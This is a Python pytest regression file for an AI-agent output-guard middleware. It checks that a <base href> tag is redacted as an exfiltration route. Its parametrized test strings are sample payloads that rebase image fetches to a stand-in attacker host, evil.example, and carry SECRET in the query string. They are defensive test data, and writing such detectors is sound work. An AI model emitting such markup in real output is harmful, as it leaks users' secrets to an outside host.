"""Regressions for the round-10 middleware detection review: a <base href> re-bases every
relative fetch after it, so it is a fetched URL, not a plain link."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    Action,
    DangerousContentValidator,
    ExfilLinkValidator,
    OutputGuard,
)


@pytest.mark.parametrize(
    "text",
    [
        '<base href="https://evil.example/">\n\n![x](x.png?d=SECRET)',
        '<base href="https://evil.example/"><img src="x.png?d=SECRET">',
        "<BASE HREF=//evil.example/><img src=x.png?d=SECRET>",
    ],
)
def test_base_href_is_not_downgraded_to_link(text: str) -> None:
    guard = OutputGuard([ExfilLinkValidator(links_action=Action.WARN), DangerousContentValidator()])
    result = guard.process(text)
    assert any(v.action is Action.REDACT for v in result.violations), result.violations
    assert "evil.example" not in result.text


def test_allowed_base_href_passes() -> None:
    v = ExfilLinkValidator(["ok.example"], links_action=Action.WARN)
    assert v.check('<base href="https://ok.example/"><img src="x.png">') == []
